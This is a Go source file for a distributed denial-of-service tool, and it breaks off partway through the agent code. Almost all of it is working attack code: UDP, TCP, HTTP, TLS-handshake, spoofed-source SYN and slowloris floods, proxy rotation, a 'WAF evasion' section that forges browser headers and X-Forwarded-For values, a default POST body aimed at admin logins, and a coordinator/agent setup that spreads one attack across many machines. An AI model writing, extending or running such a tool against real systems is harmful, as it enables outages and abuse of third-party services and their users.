// ddos.go — multi-mode DDoS stress tool
//
// Build:  go build -o ddos .
// Local:  sudo ./ddos -mode http -target https://example.com/ -threads 100 -rate 50 -duration 60s
// Coord:  ./ddos -listen :9000 -mode tls -target example.com:443 -threads 50 -duration 120s
// Agent:  ./ddos -agent 10.0.0.1:9000
//
// Modes: udp | tcp | http | tls | syn | slowloris
package main

import (
	"bufio"
	"context"
	"crypto/rand"
	"crypto/tls"
	"encoding/base64"
	"encoding/binary"
	"encoding/json"
	"errors"
	"flag"
	"fmt"
	"io"
	"math"
	mrand "math/rand"
	"net"
	"net/url"
	"os"
	"os/signal"
	"sort"
	"strconv"
	"strings"
	"sync"
	"sync/atomic"
	"syscall"
	"time"
)

const ipHdrIncl = 0x2 // IP_HDRINCL, same value on Linux and BSDs

var userAgents = []string{
	"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0 Safari/537.36",
	"Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Safari/605.1.15",
	"Mozilla/5.0 (X11; Linux x86_64; rv:125.0) Gecko/20100101 Firefox/125.0",
	"Mozilla/5.0 (iPhone; CPU iPhone OS 17_4 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Mobile/15E148 Safari/604.1",
}

var cipherPool = []uint16{
	tls.TLS_ECDHE_RSA_WITH_AES_128_GCM_SHA256,
	tls.TLS_ECDHE_RSA_WITH_AES_256_GCM_SHA384,
	tls.TLS_ECDHE_ECDSA_WITH_AES_128_GCM_SHA256,
	tls.TLS_ECDHE_ECDSA_WITH_AES_256_GCM_SHA384,
	tls.TLS_ECDHE_RSA_WITH_CHACHA20_POLY1305,
	tls.TLS_ECDHE_ECDSA_WITH_CHACHA20_POLY1305,
	tls.TLS_ECDHE_RSA_WITH_AES_128_CBC_SHA,
	tls.TLS_RSA_WITH_AES_128_GCM_SHA256,
}

// ---------- config ----------

type config struct {
	Mode     string   `json:"mode"`
	Target   string   `json:"target"`
	Threads  int      `json:"threads"`
	Duration int64    `json:"duration_ms"`
	Size     int      `json:"size"`
	Spoof    bool     `json:"spoof"`
	Rate     float64  `json:"rate"`
	SNI      string   `json:"sni"`
	Method   string   `json:"method"`
	Body     string   `json:"body"`
	XFF      bool     `json:"xff"`
	Proxies  []string `json:"proxies,omitempty"`
}

// ---------- stats ----------

type stats struct {
	pkts    atomic.Uint64
	bytes   atomic.Uint64
	errs    atomic.Uint64
	ok      atomic.Uint64
	fail    atomic.Uint64
	blocked atomic.Uint64
	hs      atomic.Uint64
	codes   sync.Map
	lat     []atomic.Int64
	latIdx  atomic.Uint64
}

func newStats() *stats { return &stats{lat: make([]atomic.Int64, 2048)} }

func (s *stats) code(c int) {
	v, _ := s.codes.LoadOrStore(strconv.Itoa(c), new(atomic.Uint64))
	v.(*atomic.Uint64).Add(1)
}

func (s *stats) latMS(d time.Duration) {
	s.lat[s.latIdx.Add(1)%uint64(len(s.lat))].Store(d.Microseconds())
}

func (s *stats) percentiles() (p50, p95, p99 time.Duration) {
	buf := make([]int64, 0, len(s.lat))
	for i := range s.lat {
		if v := s.lat[i].Load(); v > 0 {
			buf = append(buf, v)
		}
	}
	if len(buf) == 0 {
		return
	}
	sort.Slice(buf, func(i, j int) bool { return buf[i] < buf[j] })
	pick := func(p float64) time.Duration {
		return time.Duration(buf[int(float64(len(buf)-1)*p)]) * time.Microsecond
	}
	return pick(0.50), pick(0.95), pick(0.99)
}

func (s *stats) codesString() string {
	var parts []string
	s.codes.Range(func(k, v any) bool {
		parts = append(parts, fmt.Sprintf("%s:%d", k.(string), v.(*atomic.Uint64).Load()))
		return true
	})
	sort.Strings(parts)
	if len(parts) > 6 {
		parts = parts[:6]
	}
	return strings.Join(parts, " ")
}

type report struct {
	Pkts    uint64 `json:"pkts"`
	Bytes   uint64 `json:"bytes"`
	Errs    uint64 `json:"errs"`
	OK      uint64 `json:"ok"`
	Fail    uint64 `json:"fail"`
	Blocked uint64 `json:"blocked"`
	HS      uint64 `json:"hs"`
}

func (s *stats) report() report {
	return report{
		Pkts: s.pkts.Load(), Bytes: s.bytes.Load(), Errs: s.errs.Load(),
		OK: s.ok.Load(), Fail: s.fail.Load(), Blocked: s.blocked.Load(), HS: s.hs.Load(),
	}
}

func (s *stats) add(r report) {
	s.pkts.Add(r.Pkts)
	s.bytes.Add(r.Bytes)
	s.errs.Add(r.Errs)
	s.ok.Add(r.OK)
	s.fail.Add(r.Fail)
	s.blocked.Add(r.Blocked)
	s.hs.Add(r.HS)
}

// ---------- rate limiter ----------

type limiter struct {
	mu     sync.Mutex
	tokens float64
	rate   float64
	burst  float64
	last   time.Time
}

func newLimiter(pps float64) *limiter {
	if pps <= 0 {
		return nil
	}
	b := math.Max(pps/10, 1)
	return &limiter{rate: pps, burst: b, tokens: b, last: time.Now()}
}

func (l *limiter) wait(ctx context.Context) bool {
	if l == nil {
		return true
	}
	for {
		l.mu.Lock()
		now := time.Now()
		l.tokens += now.Sub(l.last).Seconds() * l.rate
		if l.tokens > l.burst {
			l.tokens = l.burst
		}
		l.last = now
		if l.tokens >= 1 {
			l.tokens--
			l.mu.Unlock()
			return true
		}
		d := time.Duration((1 - l.tokens) / l.rate * float64(time.Second))
		l.mu.Unlock()
		if d < 50*time.Microsecond {
			d = 50 * time.Microsecond
		}
		select {
		case <-time.After(d):
		case <-ctx.Done():
			return false
		}
	}
}

// ---------- proxy pool ----------

type proxy struct {
	kind string // "http" or "socks5"
	addr string
	user string
	pass string
}

type proxyPool struct {
	list []proxy
	i    atomic.Uint64
}

type bufConn struct {
	net.Conn
	r *bufio.Reader
}

func (b *bufConn) Read(p []byte) (int, error) { return b.r.Read(p) }

func parseProxy(s string) (*proxy, error) {
	if !strings.Contains(s, "://") {
		s = "socks5://" + s
	}
	u, err := url.Parse(s)
	if err != nil {
		return nil, err
	}
	p := &proxy{kind: u.Scheme}
	if p.kind != "http" && p.kind != "socks5" {
		return nil, fmt.Errorf("unsupported proxy scheme %q", u.Scheme)
	}
	host, port, err := net.SplitHostPort(u.Host)
	if err != nil {
		host, port = u.Host, "1080"
		if p.kind == "http" {
			port = "8080"
		}
	}
	p.addr = net.JoinHostPort(host, port)
	if u.User != nil {
		p.user = u.User.Username()
		p.pass, _ = u.User.Password()
	}
	return p, nil
}

func newProxyPool(lines []string) *proxyPool {
	pool := &proxyPool{}
	for _, l := range lines {
		l = strings.TrimSpace(l)
		if l == "" || strings.HasPrefix(l, "#") {
			continue
		}
		if p, err := parseProxy(l); err == nil {
			pool.list = append(pool.list, *p)
		} else {
			fmt.Fprintf(os.Stderr, "skip proxy %q: %v\n", l, err)
		}
	}
	return pool
}

func (p *proxyPool) next() *proxy {
	if p == nil || len(p.list) == 0 {
		return nil
	}
	return &p.list[p.i.Add(1)%uint64(len(p.list))]
}

func (p *proxyPool) dial(ctx context.Context, addr string) (net.Conn, error) {
	if p == nil || len(p.list) == 0 {
		return (&net.Dialer{Timeout: 5 * time.Second}).DialContext(ctx, "tcp", addr)
	}
	var last error
	for attempt := 0; attempt < 3; attempt++ {
		px := p.next()
		c, err := px.dial(ctx, addr)
		if err == nil {
			return c, nil
		}
		last = err
	}
	return nil, last
}

func (p *proxy) dial(ctx context.Context, addr string) (net.Conn, error) {
	c, err := (&net.Dialer{Timeout: 6 * time.Second}).DialContext(ctx, "tcp", p.addr)
	if err != nil {
		return nil, err
	}
	c.SetDeadline(time.Now().Add(9 * time.Second))
	if p.kind == "http" {
		br := bufio.NewReader(c)
		if err := p.httpConnect(c, br, addr); err != nil {
			c.Close()
			return nil, err
		}
		c.SetDeadline(time.Time{})
		return &bufConn{Conn: c, r: br}, nil
	}
	if err := p.socks5(c, addr); err != nil {
		c.Close()
		return nil, err
	}
	c.SetDeadline(time.Time{})
	return c, nil
}

func (p *proxy) httpConnect(c net.Conn, br *bufio.Reader, addr string) error {
	var b strings.Builder
	b.WriteString("CONNECT " + addr + " HTTP/1.1\r\nHost: " + addr + "\r\n")
	if p.user != "" {
		b.WriteString("Proxy-Authorization: Basic " +
			base64.StdEncoding.EncodeToString([]byte(p.user+":"+p.pass)) + "\r\n")
	}
	b.WriteString("\r\n")
	if _, err := c.Write([]byte(b.String())); err != nil {
		return err
	}
	line, err := br.ReadString('\n')
	if err != nil {
		return err
	}
	if !strings.Contains(line, " 200") {
		return fmt.Errorf("proxy: %s", strings.TrimSpace(line))
	}
	for {
		l, err := br.ReadString('\n')
		if err != nil {
			return err
		}
		if l == "\r\n" || l == "\n" {
			return nil
		}
	}
}

func (p *proxy) socks5(c net.Conn, addr string) error {
	host, portStr, err := net.SplitHostPort(addr)
	if err != nil {
		return err
	}
	port, err := strconv.Atoi(portStr)
	if err != nil {
		return err
	}

	methods := []byte{0x00}
	if p.user != "" {
		methods = []byte{0x00, 0x02}
	}
	if _, err := c.Write(append([]byte{0x05, byte(len(methods))}, methods...)); err != nil {
		return err
	}
	rep := make([]byte, 2)
	if _, err := io.ReadFull(c, rep); err != nil {
		return err
	}
	if rep[0] != 0x05 {
		return errors.New("socks5: bad version")
	}
	switch rep[1] {
	case 0x00:
	case 0x02:
		if p.user == "" {
			return errors.New("socks5: auth required")
		}
		b := []byte{0x01, byte(len(p.user))}
		b = append(b, p.user...)
		b = append(b, byte(len(p.pass)))
		b = append(b, p.pass...)
		if _, err := c.Write(b); err != nil {
			return err
		}
		if _, err := io.ReadFull(c, rep); err != nil {
			return err
		}
		if rep[1] != 0x00 {
			return errors.New("socks5: auth failed")
		}
	default:
		return errors.New("socks5: no acceptable method")
	}

	req := []byte{0x05, 0x01, 0x00}
	if ip := net.ParseIP(host); ip != nil && ip.To4() != nil {
		req = append(req, 0x01)
		req = append(req, ip.To4()...)
	} else {
		if len(host) > 255 {
			return errors.New("socks5: host too long")
		}
		req = append(req, 0x03, byte(len(host)))
		req = append(req, host...)
	}
	req = append(req, byte(port>>8), byte(port))
	if _, err := c.Write(req); err != nil {
		return err
	}

	hdr := make([]byte, 4)
	if _, err := io.ReadFull(c, hdr); err != nil {
		return err
	}
	if hdr[1] != 0x00 {
		return fmt.Errorf("socks5: connect failed (code %d)", hdr[1])
	}
	switch hdr[3] {
	case 0x01:
		_, err = io.CopyN(io.Discard, c, 4)
	case 0x03:
		l := make([]byte, 1)
		if _, err = io.ReadFull(c, l); err == nil {
			_, err = io.CopyN(io.Discard, c, int64(l[0]))
		}
	case 0x04:
		_, err = io.CopyN(io.Discard, c, 16)
	default:
		return errors.New("socks5: bad atyp")
	}
	if err != nil {
		return err
	}
	_, err = io.CopyN(io.Discard, c, 2)
	return err
}

// ---------- main ----------

func main() {
	mode := flag.String("mode", "udp", "udp | tcp | http | tls | syn | slowloris")
	target := flag.String("target", "", "target host:port, or full URL for http/tls")
	threads := flag.Int("threads", 64, "concurrent workers")
	dur := flag.Duration("duration", 30*time.Second, "run time (0 = until Ctrl-C)")
	size := flag.Int("size", 1024, "payload bytes (udp/tcp)")
	spoof := flag.Bool("spoof", true, "syn: randomize source IPs (needs root)")
	rate := flag.Float64("rate", 0, "global packets/requests per second (0 = unlimited)")
	sni := flag.String("sni", "", "tls: fixed SNI (default: randomized)")
	proxyFile := flag.String("proxy", "", "file with http:// or socks5:// proxies, one per line")
	listen := flag.String("listen", "", "run as coordinator on this address")
	agentAddr := flag.String("agent", "", "run as agent, connect to coordinator")
	method := flag.String("method", "GET", "http: GET | POST")
	body := flag.String("body", "log=admin&pwd=admin", "http: body for POST")
	xff := flag.Bool("xff", true, "http: send random X-Forwarded-For / X-Real-IP")
	fetch := flag.Bool("fetch", false, "collect + validate proxies from public sources, then exit")
	out := flag.String("out", "proxies.txt", "output file for -fetch")
	sources := flag.String("sources", "", "extra source URLs for -fetch, comma separated")
	flag.Parse()

	cfg := &config{
		Mode: *mode, Target: *target, Threads: *threads,
		Duration: int64(*dur / time.Millisecond), Size: *size,
		Spoof: *spoof, Rate: *rate, SNI: *sni,
		Method: *method, Body: *body, XFF: *xff,
	}

	if *fetch {
		if err := runFetch(*out, *sources, *threads, "http://cp.cloudflare.com/generate_204"); err != nil {
			fatal(err)
		}
		return
	}

	switch {
	case *listen != "":
		if err := coordinator(*listen, cfg, *proxyFile); err != nil {
			fatal(err)
		}
		return

	case *agentAddr != "":
		if err := agent(*agentAddr, *threads); err != nil {
			fatal(err)
		}
		return
	}

	if cfg.Target == "" || cfg.Threads < 1 {
		fmt.Fprintln(os.Stderr, "usage: ddos -mode <udp|tcp|http|tls|syn|slowloris> -target host:port [-threads N] [-rate PPS] [-duration 30s]")
		os.Exit(1)
	}
	if cfg.Size < 1 {
		cfg.Size = 1
	}

	var pool *proxyPool
	if *proxyFile != "" {
		lines, err := readLines(*proxyFile)
		fatal(err)
		pool = newProxyPool(lines)
		fmt.Printf("loaded %d proxies\n", len(pool.list))
	}

	base, stopSig := signal.NotifyContext(context.Background(), os.Interrupt, syscall.SIGTERM)
	defer stopSig()
	ctx := base
	if *dur > 0 {
		var cancel context.CancelFunc
		ctx, cancel = context.WithTimeout(base, *dur)
		defer cancel()
	}

	fmt.Printf("mode=%s target=%s workers=%d rate=%.0f/s duration=%s\n",
		cfg.Mode, cfg.Target, cfg.Threads, cfg.Rate, *dur)

	st := newStats()
	go live(ctx, st, nil)
	start := time.Now()
	if err := run(ctx, cfg, st, pool); err != nil {
		fatal(err)
	}
	summary(st, time.Since(start))
}

// ---------- runner ----------

func run(ctx context.Context, cfg *config, st *stats, pool *proxyPool) error {
	if cfg.Threads < 1 {
		cfg.Threads = 1
	}
	var wg sync.WaitGroup

	spawn := func(fn func(context.Context, *limiter, int64)) {
		for i := 0; i < cfg.Threads; i++ {
			lim := newLimiter(cfg.Rate / float64(cfg.Threads))
			seed := time.Now().UnixNano() + int64(i)*7919
			wg.Add(1)
			go func() {
				defer wg.Done()
				fn(ctx, lim, seed)
			}()
		}
	}

	switch cfg.Mode {
	case "udp":
		addr, err := net.ResolveUDPAddr("udp", cfg.Target)
		if err != nil {
			return err
		}
		spawn(func(c context.Context, l *limiter, s int64) {
			udpWorker(c, l, st, addr, payload(cfg.Size, s))
		})

	case "tcp":
		spawn(func(c context.Context, l *limiter, s int64) {
			tcpWorker(c, l, st, pool, cfg.Target, payload(cfg.Size, s))
		})

	case "http", "tls", "slowloris":
		raw := cfg.Target
		if !strings.Contains(raw, "://") {
			raw = "http://" + raw
		}
		u, err := url.Parse(raw)
		if err != nil {
			return err
		}
		port := u.Port()
		if port == "" {
			if u.Scheme == "https" || cfg.Mode == "tls" {
				port = "443"
			} else {
				port = "80"
			}
		}
		hostPort := net.JoinHostPort(u.Hostname(), port)

		switch cfg.Mode {
		case "http":
			spawn(func(c context.Context, l *limiter, s int64) {
				httpWorker(c, l, st, pool, u, hostPort, u.Host, cfg.Method, cfg.Body, cfg.XFF)
			})
		case "tls":
			spawn(func(c context.Context, l *limiter, s int64) {
				tlsWorker(c, l, st, pool, hostPort, u.Hostname(), cfg.SNI, s)
			})
		case "slowloris":
			spawn(func(c context.Context, l *limiter, s int64) {
				slowlorisWorker(c, l, st, pool, hostPort, u.Host, s)
			})
		}

	case "syn":
		host, port := splitHostPort(cfg.Target)
		dstIP, err := resolveIP(host)
		if err != nil {
			return err
		}
		local := net.IP(nil)
		pend := &sync.Map{}
		if !cfg.Spoof {
			local = localIP(dstIP)
			go synSniffer(ctx, st, dstIP, port, pend)
			go prunePending(ctx, pend)
		}
		spawn(func(c context.Context, l *limiter, s int64) {
			synWorker(c, l, st, dstIP, local, port, s, pend)
		})

	default:
		return fmt.Errorf("unknown mode %q", cfg.Mode)
	}

	wg.Wait()
	return nil
}

// ---------- workers ----------

func udpWorker(ctx context.Context, lim *limiter, st *stats, addr *net.UDPAddr, p []byte) {
	conn, err := net.ListenUDP("udp", nil)
	if err != nil {
		st.errs.Add(1)
		return
	}
	defer conn.Close()
	if raw, err := conn.SyscallConn(); err == nil {
		raw.Control(func(fd uintptr) {
			syscall.SetsockoptInt(int(fd), syscall.SOL_SOCKET, syscall.SO_RCVBUF, 65536)
		})
	}
	for {
		if !lim.wait(ctx) {
			return
		}
		n, err := conn.WriteToUDP(p, addr)
		if err != nil {
			st.errs.Add(1)
			st.fail.Add(1)
			continue
		}
		st.pkts.Add(1)
		st.bytes.Add(uint64(n))
	}
}

func tcpWorker(ctx context.Context, lim *limiter, st *stats, pool *proxyPool, addr string, p []byte) {
	for {
		if !lim.wait(ctx) {
			return
		}
		conn, err := pool.dial(ctx, addr)
		if err != nil {
			st.errs.Add(1)
			st.fail.Add(1)
			continue
		}
		conn.SetDeadline(time.Now().Add(5 * time.Second))
		if _, err := conn.Write(p); err == nil {
			st.ok.Add(1)
			st.pkts.Add(1)
			st.bytes.Add(uint64(len(p)))
			io.CopyN(io.Discard, conn, 512)
		} else {
			st.errs.Add(1)
			st.fail.Add(1)
		}
		conn.Close()
	}
}

func httpWorker(ctx context.Context, lim *limiter, st *stats, pool *proxyPool, u *url.URL, hostPort, host, method, body string, xff bool) {
	rnd := newRand()
	for {
		if !lim.wait(ctx) {
			return
		}
		conn, err := pool.dial(ctx, hostPort)
		if err != nil {
			st.errs.Add(1)
			st.fail.Add(1)
			continue
		}
		if u.Scheme == "https" {
			tc := tls.Client(conn, &tls.Config{InsecureSkipVerify: true, ServerName: u.Hostname()})
			if err := tc.HandshakeContext(ctx); err != nil {
				conn.Close()
				st.fail.Add(1)
				continue
			}
			conn = tc
		}

		target := mutatePath(u.Path, rnd) + "?" + randStr(rnd, 10)
		var req string
		if method == "POST" {
			req = fmt.Sprintf("POST %s HTTP/1.1\r\n%sContent-Type: application/x-www-form-urlencoded\r\nContent-Length: %d\r\n\r\n%s",
				target, browserHeaders(rnd, host, xff), len(body), body)
		} else {
			req = fmt.Sprintf("GET %s HTTP/1.1\r\n%s", target, browserHeaders(rnd, host, xff))
		}

		start := time.Now()
		conn.SetWriteDeadline(time.Now().Add(5 * time.Second))
		if _, err := conn.Write([]byte(req)); err != nil {
			st.errs.Add(1)
			st.fail.Add(1)
			conn.Close()
			continue
		}
		st.pkts.Add(1)
		st.bytes.Add(uint64(len(req)))

		conn.SetReadDeadline(time.Now().Add(15 * time.Second))
		br := bufio.NewReader(conn)
		line, err := br.ReadString('\n')
		if err != nil {
			st.fail.Add(1)
			conn.Close()
			continue
		}

		mitigated := false
		for {
			h, herr := br.ReadString('\n')
			if herr != nil {
				break
			}
			if h == "\r\n" || h == "\n" {
				break
			}
			if strings.HasPrefix(strings.ToLower(h), "cf-mitigated:") {
				mitigated = true
			}
		}

		fields := strings.Fields(line)
		if len(fields) < 2 {
			st.fail.Add(1)
			conn.Close()
			continue
		}
		code, cerr := strconv.Atoi(fields[1])
		if cerr != nil {
			st.fail.Add(1)
			conn.Close()
			continue
		}
		st.code(code)
		st.latMS(time.Since(start))
		switch {
		case mitigated || code == 403 || code == 429 || code == 503:
			st.blocked.Add(1)
			st.fail.Add(1)
		case code < 400:
			st.ok.Add(1)
		default:
			st.fail.Add(1)
		}
		conn.Close()
	}
}

func tlsWorker(ctx context.Context, lim *limiter, st *stats, pool *proxyPool, hostPort, host, sni string, seed int64) {
	rnd := mrand.New(mrand.NewSource(seed))
	for {
		if !lim.wait(ctx) {
			return
		}
		conn, err := pool.dial(ctx, hostPort)
		if err != nil {
			st.errs.Add(1)
			st.fail.Add(1)
			continue
		}
		name := sni
		if name == "" {
			if rnd.Intn(2) == 0 {
				name = host
			} else {
				name = randStr(rnd, 8) + "." + host
			}
		}
		tc := tls.Client(conn, &tls.Config{
			InsecureSkipVerify: true,
			ServerName:         name,
			MinVersion:         tls.VersionTLS12,
			CipherSuites:       []uint16{cipherPool[rnd.Intn(len(cipherPool))]},
		})
		tc.SetDeadline(time.Now().Add(10 * time.Second))

		start := time.Now()
		err = tc.HandshakeContext(ctx)
		lat := time.Since(start)
		if err != nil {
			st.errs.Add(1)
			st.fail.Add(1)
		} else {
			st.hs.Add(1)
			st.ok.Add(1)
			st.latMS(lat)
		}
		st.pkts.Add(1)
		tc.Close()
	}
}

func slowlorisWorker(ctx context.Context, lim *limiter, st *stats, pool *proxyPool, hostPort, hostHeader string, seed int64) {
	rnd := mrand.New(mrand.NewSource(seed))
	for {
		if !lim.wait(ctx) {
			return
		}
		conn, err := pool.dial(ctx, hostPort)
		if err != nil {
			st.errs.Add(1)
			st.fail.Add(1)
			time.Sleep(200 * time.Millisecond)
			continue
		}
		conn.Write([]byte(fmt.Sprintf("GET /%s HTTP/1.1\r\nHost: %s\r\nUser-Agent: %s\r\nAccept: text/html\r\n",
			randStr(rnd, 6), hostHeader, userAgents[rnd.Intn(len(userAgents))])))
		st.pkts.Add(1)
		st.ok.Add(1)

		for {
			select {
			case <-ctx.Done():
				conn.Close()
				return
			case <-time.After(8 * time.Second):
				if _, err := conn.Write([]byte(fmt.Sprintf("X-a: %d\r\n", rnd.Intn(5000)))); err != nil {
					conn.Close()
					goto redial
				}
				st.pkts.Add(1)
			}
		}
	redial:
	}
}

func synWorker(ctx context.Context, lim *limiter, st *stats, dst, local net.IP, dstPort int, seed int64, pend *sync.Map) {
	rnd := mrand.New(mrand.NewSource(seed))
	fd, err := syscall.Socket(syscall.AF_INET, syscall.SOCK_RAW, syscall.IPPROTO_TCP)
	if err != nil {
		fmt.Fprintf(os.Stderr, "raw socket failed: %v (need root)\n", err)
		st.errs.Add(1)
		return
	}
	defer syscall.Close(fd)
	if err := syscall.SetsockoptInt(fd, syscall.IPPROTO_IP, ipHdrIncl, 1); err != nil {
		fmt.Fprintf(os.Stderr, "IP_HDRINCL failed: %v\n", err)
		st.errs.Add(1)
		return
	}

	d4 := dst.To4()
	var sa syscall.SockaddrInet4
	copy(sa.Addr[:], d4)

	for {
		if !lim.wait(ctx) {
			return
		}
		src := local
		if src == nil {
			src = randomIP(rnd)
		}
		seq := rnd.Uint32()
		if local != nil {
			pend.Store(seq, time.Now())
		}
		pkt := buildSYN(src.To4(), d4, uint16(rnd.Intn(64511)+1024), uint16(dstPort), seq, rnd)
		if err := syscall.Sendto(fd, pkt, 0, &sa); err != nil {
			st.errs.Add(1)
			st.fail.Add(1)
			continue
		}
		st.pkts.Add(1)
		st.bytes.Add(uint64(len(pkt)))
	}
}

// ---------- SYN reply sniffer ----------

func synSniffer(ctx context.Context, st *stats, dst net.IP, dstPort int, pend *sync.Map) {
	fd, err := syscall.Socket(syscall.AF_INET, syscall.SOCK_RAW, syscall.IPPROTO_TCP)
	if err != nil {
		fmt.Fprintf(os.Stderr, "sniffer: %v (butuh root)\n", err)
		return
	}
	defer syscall.Close(fd)

	var sa syscall.SockaddrInet4
	copy(sa.Addr[:], dst.To4())
	sa.Port = dstPort
	if err := syscall.Bind(fd, &sa); err != nil {
		fmt.Fprintf(os.Stderr, "sniffer bind: %v\n", err)
		return
	}
	syscall.SetsockoptInt(fd, syscall.SOL_SOCKET, syscall.SO_RCVBUF, 4<<20)
	syscall.SetsockoptTimeval(fd, syscall.SOL_SOCKET, syscall.SO_RCVTIMEO,
		&syscall.Timeval{Usec: 300000})

	buf := make([]byte, 2048)
	for {
		select {
		case <-ctx.Done():
			return
		default:
		}
		n, _, err := syscall.Recvfrom(fd, buf, 0)
		if err != nil || n < 40 {
			continue
		}
		ihl := int(buf[0]&0x0f) * 4
		if ihl < 20 || n < ihl+20 || buf[9] != syscall.IPPROTO_TCP {
			continue
		}
		tcp := buf[ihl:]
		if tcp[13]&0x04 != 0 {
			st.fail.Add(1)
			continue
		}
		if tcp[13]&0x12 != 0x12 {
			continue
		}
		if v, ok := pend.LoadAndDelete(binary.BigEndian.Uint32(tcp[8:12]) - 1); ok {
			st.latMS(time.Since(v.(time.Time)))
			st.ok.Add(1)
		}
	}
}

func prunePending(ctx context.Context, pend *sync.Map) {
	t := time.NewTicker(time.Second)
	defer t.Stop()
	for {
		select {
		case <-ctx.Done():
			return
		case <-t.C:
			cut := time.Now().Add(-5 * time.Second)
			pend.Range(func(k, v any) bool {
				if v.(time.Time).Before(cut) {
					pend.Delete(k)
				}
				return true
			})
		}
	}
}

// ---------- WAF evasion helpers ----------

func browserHeaders(rnd *mrand.Rand, host string, xff bool) string {
	var b strings.Builder
	fmt.Fprintf(&b, "Host: %s\r\n", host)
	fmt.Fprintf(&b, "User-Agent: %s\r\n", userAgents[rnd.Intn(len(userAgents))])
	b.WriteString("Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8\r\n")
	b.WriteString("Accept-Language: id-ID,id;q=0.9,en-US;q=0.8,en;q=0.7\r\n")
	b.WriteString("Accept-Encoding: gzip, deflate, br\r\n")
	b.WriteString("Upgrade-Insecure-Requests: 1\r\n")
	b.WriteString("Sec-Fetch-Dest: document\r\nSec-Fetch-Mode: navigate\r\nSec-Fetch-Site: none\r\nSec-Fetch-User: ?1\r\n")
	b.WriteString("sec-ch-ua: \"Chromium\";v=\"124\", \"Google Chrome\";v=\"124\", \"Not-A.Brand\";v=\"99\"\r\n")
	b.WriteString("sec-ch-ua-mobile: ?0\r\n")
	b.WriteString("sec-ch-ua-platform: \"Windows\"\r\n")
	fmt.Fprintf(&b, "Referer: https://%s/\r\n", host)
	if xff {
		fmt.Fprintf(&b, "X-Forwarded-For: %s\r\n", randomIP(rnd))
		fmt.Fprintf(&b, "X-Real-IP: %s\r\n", randomIP(rnd))
	}
	b.WriteString("Connection: close\r\n\r\n")
	return b.String()
}

func mutatePath(p string, rnd *mrand.Rand) string {
	if p == "" || p == "/" {
		return "/"
	}
	switch rnd.Intn(3) {
	case 0:
		return p + "/"
	case 1:
		return "//" + strings.TrimPrefix(p, "/")
	default:
		return p
	}
}

// ---------- packet building ----------

func buildSYN(src, dst net.IP, sport, dport uint16, seq uint32, rnd *mrand.Rand) []byte {
	pkt := make([]byte, 40)
	pkt[0] = 0x45
	binary.BigEndian.PutUint16(pkt[2:4], 40)
	binary.BigEndian.PutUint16(pkt[4:6], uint16(rnd.Intn(65535)))
	pkt[8] = 64
	pkt[9] = syscall.IPPROTO_TCP
	copy(pkt[12:16], src)
	copy(pkt[16:20], dst)
	binary.BigEndian.PutUint16(pkt[10:12], checksum(pkt[:20]))

	tcp := pkt[20:]
	binary.BigEndian.PutUint16(tcp[0:2], sport)
	binary.BigEndian.PutUint16(tcp[2:4], dport)
	binary.BigEndian.PutUint32(tcp[4:8], seq)
	tcp[12] = 5 << 4
	tcp[13] = 0x02
	binary.BigEndian.PutUint16(tcp[14:16], 64240)

	ph := make([]byte, 32)
	copy(ph[0:4], src)
	copy(ph[4:8], dst)
	ph[9] = syscall.IPPROTO_TCP
	binary.BigEndian.PutUint16(ph[10:12], 20)
	copy(ph[12:], tcp)
	binary.BigEndian.PutUint16(tcp[16:18], checksum(ph))

	return pkt
}

func checksum(b []byte) uint16 {
	var s uint32
	for i := 0; i+1 < len(b); i += 2 {
		s += uint32(b[i])<<8 | uint32(b[i+1])
	}
	if len(b)%2 == 1 {
		s += uint32(b[len(b)-1]) << 8
	}
	for s>>16 != 0 {
		s = (s & 0xffff) + (s >> 16)
	}
	return ^uint16(s)
}

// ---------- distributed: coordinator ----------

type agentState struct {
	id   int
	conn net.Conn
	enc  *json.Encoder
}

func coordinator(listen string, cfg *config, proxyFile string) error {
	if proxyFile != "" {
		lines, err := readLines(proxyFile)
		if err != nil {
			return err
		}
		cfg.Proxies = lines
	}

	ln, err := net.Listen("tcp", listen)
	if err != nil {
		return err
	}
	defer ln.Close()

	ctx, stopSig := signal.NotifyContext(context.Background(), os.Interrupt, syscall.SIGTERM)
	defer stopSig()

	agg := newStats()
	var mu sync.Mutex
	agents := map[int]*agentState{}

	fmt.Printf("coordinator %s — mode=%s target=%s workers/agent=%d\n",
		listen, cfg.Mode, cfg.Target, cfg.Threads)
	go live(ctx, agg, func() int {
		mu.Lock()
		defer mu.Unlock()
		return len(agents)
	})

	go func() {
		id := 0
		for {
			c, err := ln.Accept()
			if err != nil {
				return
			}
			id++
			a := &agentState{id: id, conn: c, enc: json.NewEncoder(c)}
			if err := a.enc.Encode(cfg); err != nil {
				c.Close()
				continue
			}
			mu.Lock()
			agents[id] = a
			mu.Unlock()
			fmt.Printf("\n[agent %d up from %s] ", id, c.RemoteAddr())
			go func(a *agentState) {
				dec := json.NewDecoder(a.conn)
				for {
					var r report
					if err := dec.Decode(&r); err != nil {
						break
					}
					agg.add(r)
				}
				a.conn.Close()
				mu.Lock()
				delete(agents, a.id)
				mu.Unlock()
				fmt.Printf("\n[agent %d down] ", a.id)
			}(a)
		}
	}()

	start := time.Now()
	if cfg.Duration > 0 {
		select {
		case <-ctx.Done():
		case <-time.After(time.Duration(cfg.Duration) * time.Millisecond):
		}
	} else {
		<-ctx.Done()
	}

	mu.Lock()
	for _, a := range agents {
		a.enc.Encode(map[string]string{"cmd": "stop"})
	}
	mu.Unlock()
	time.Sleep(1500 * time.Millisecond)

	mu.Lock()
	for _, a := range agents {
		a.conn.Close()
	}
	mu.Unlock()
	ln.Close()

	summary(agg, time.Since(start))
	return nil
}

// ---------- distributed: agent ----------

func agent(addr string, localThreads int) error {
	conn, err := net.DialTimeout("tcp", addr, 10*time.Second)
	if err != nil {
		return err
	}
	defer conn.Close()

	dec := json.NewDecoder(conn)
	var cfg config
	if err := dec.Decode(&cfg); err != nil {
		return err
	}
	if localThreads > 0 {
		cfg.Threads = localThreads
	}

	ctx, cancel := context.WithCancel(context.Background())
	defer cancel()
	if cfg.Duration > 0 {
		var c context.CancelFunc
		ctx, c = context.WithTimeout(ctx, time.Duration(cfg.Duration)*time.Millisecond)
		defer c()
	}

	fmt.Printf("agent: mode=%s target=%s workers=%d rate=%.0f/s\n",
